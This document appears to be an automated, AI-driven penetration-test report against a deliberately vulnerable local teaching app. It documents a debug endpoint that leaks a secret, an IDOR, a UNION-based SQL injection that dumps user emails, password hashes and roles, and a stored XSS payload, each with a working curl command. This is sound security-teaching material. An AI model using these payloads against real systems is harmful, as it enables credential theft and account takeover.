# Redline engagement report

| | |
|---|---|
| Run | `2026-12-25T14-45-30-926Z` |
| Target | `http://127.0.0.1:4010` (local teaching target) |
| Model | `deepseek-v4.1-flash` via `https://api.particle.ai/v1` |
| Started | 2026-12-25T14:45:30.930Z |
| Wall clock | 80.8s |
| Requests | 9 / 120 |
| Findings | 4 |
| Protected | 1 |

## Findings (4)

### 1. Unauthenticated debug endpoint discloses session-signing secret and internal config — CRITICAL

- **Route:** `/admin/debug`
- **Transcript:** `tx_2026-12-25T14-45-30_001`
- **Request:** `GET /admin/debug HTTP/1.1`
- **Status:** 200 · 3ms

Response evidence (first 300 chars):

```text
{"app":"redline-supply","version":"2.4.1","env":"development","node":"v26.7.0","uptimeSeconds":194,"db":{"engine":"sqlite","path":"/Users/shk/experiments/redline/target/seed.sql","tables":["users","orders","notes"]},"config":{"SESSION_SECRET":"rl_dev_session_9f2c1a7b4e8d0356","FEATURE_FLAGS":{"refun
```

**Why this proves it:** GET /admin/debug returns 200 with no auth check and leaks the session-signing key plus internal paths and flags, including `"SESSION_SECRET":"rl_dev_session_9f2c1a7b4e8d0356"` and `"path":"/Users/shk/experiments/redline/target/seed.sql"`

```bash
curl -s http://127.0.0.1:4010/admin/debug
```

_Proof marker machine-checked against the transcript: `"SESSION_SECRET":"rl_dev_session_9f2c1a7b4e8d0356"`_

### 2. IDOR: unauthenticated access to any order's PII and card data via GET /api/orders/:id — HIGH

- **Route:** `/api/orders/:id`
- **Transcript:** `tx_2026-12-25T14-45-30_002`
- **Request:** `GET /api/orders/1003 HTTP/1.1`
- **Status:** 200 · 2ms

Response evidence (first 300 chars):

```text
{"session":null,"order":{"id":1003,"user_id":2,"item":"Rackmount UPS 1500VA","amount_cents":41900,"shipping_address":"9 Foundry Lane, Austin TX","card_last4":"1881","created_at":"2026-11-11T12:40:00Z"}}
```

**Why this proves it:** The handler returns the order object without any ownership check — the response has `"session":null` yet still discloses order 1003 belonging to `"user_id":2` including `"shipping_address":"9 Foundry Lane, Austin TX"` and `"card_last4":"1881"`

```bash
curl -s http://127.0.0.1:4010/api/orders/1003
```

_Proof marker machine-checked against the transcript: `9 Foundry Lane, Austin TX`_

### 3. UNION-based SQL injection in /api/search q parameter exposes user credentials — CRITICAL

- **Route:** `/api/search`
- **Transcript:** `tx_2026-12-25T14-45-30_003`
- **Request:** `GET /api/search?q=%27%20UNION%20SELECT%20email,password_hash,role%20FROM%20users%20-- HTTP/1.1`
- **Status:** 200 · 3ms

Response evidence (first 300 chars):

```text
{"query":"SELECT id, item, amount_cents FROM orders WHERE item LIKE '%' UNION SELECT email,password_hash,role FROM users --%' LIMIT 25","count":12,"rows":[{"id":1001,"item":"Kestrel mechanical keyboard","amount_cents":18900},{"id":1002,"item":"Nocturne headphones","amount_cents":24900},{"id":1003,"i
```

**Why this proves it:** The reflected query string shows the q value concatenated raw into the LIKE clause, and the UNION payload returned user rows with `"id":"admin@redline.local","item":"0c8b7c3bddd5b0c9d2bcf35d4bda7827","amount_cents":"admin"` leaking emails, password hashes and roles.

```bash
curl -s "http://127.0.0.1:4010/api/search?q='%20UNION%20SELECT%20email,password_hash,role%20FROM%20users%20--"
```

_Proof marker machine-checked against the transcript: `"id":"admin@redline.local","item":"0c8b7c3bddd5b0c9d2bcf35d4bda7827","amount_cents":"admin"`_

### 4. Stored XSS via unescaped note.body in GET /api/notes/:id HTML sink — HIGH

- **Route:** `/api/notes/:id`
- **Transcript:** `tx_2026-12-25T14-45-30_009`
- **Request:** `GET /api/notes/8 HTTP/1.1`
- **Status:** 200 · 1ms

Response evidence (first 300 chars):

```text
<html><body>
<h2>Note #8</h2>
<p>by redline · 2026-12-25T14:46:43.839Z</p>
<div class="note-body"><img src=x onerror=alert(document.domain)><script>alert('xss')</script></div>
</body></html>
```

**Why this proves it:** The note detail handler interpolates stored note content into HTML without escaping, returning live markup `<img src=x onerror=alert(document.domain)><script>alert('xss')</script>` inside `<div class="note-body">`, which executes in the victim's browser on view.

```bash
curl -s http://127.0.0.1:4010/api/notes/8
```

_Proof marker machine-checked against the transcript: `<img src=x onerror=alert(document.domain)><script>alert('xss')</script>`_

## Protected (1)

Routes that looked exploitable and refused. These are outcomes too.

- **`/admin/stats`** — HTTP 403 · `tx_2026-12-25T14-45-30_004`
  - HTTP 403 — the route refused access; no sensitive data returned
  - Request: `GET /admin/stats HTTP/1.1`

## Hypotheses

| Route | Status | Attempts | Reasoning |
|---|---|---|---|
| `GET /admin/debug` | verified | 1 | The handler returns config.SESSION_SECRET, filesystem paths and feature flags with no authentication or session check wh |
| `GET /api/orders/:id` | verified | 1 | The handler looks up the order purely by req.params.id and never compares order.user_id against readSession(req), so req |
| `GET /api/search` | verified | 1 | The q parameter is concatenated directly into the SQL string (`WHERE item LIKE '%${q}%'`) with no parameterisation, so a |
| `GET /admin/stats` | protected | 1 | This decoy route gates on an `X-Internal: 1` header plus a per-boot HMAC signature (`signInternal(req.method, req.path)` |
| `POST /api/notes` | refuted | 3 | POST /api/notes stores the body verbatim via String(body) into sqlite and GET /api/notes/:id later interpolates it into  |
| `GET /api/notes/:id` | verified | 2 | Stored XSS sink: the handler interpolates note.body directly into an HTML response (`<div class="note-body">${note.body} |

## Scope and method

- Recon parsed 10 real routes from `target/server.ts`.
- 9 HTTP transcripts recorded under `runs/2026-12-25T14-45-30-926Z/transcripts.jsonl`.
- Every finding is backed by a 2xx transcript whose body contains the quoted marker.
- 401/403 responses cannot become findings; they are recorded as protected.
- The target is a deliberately vulnerable app shipped in this repo. This is a teaching lab, not a scanner.
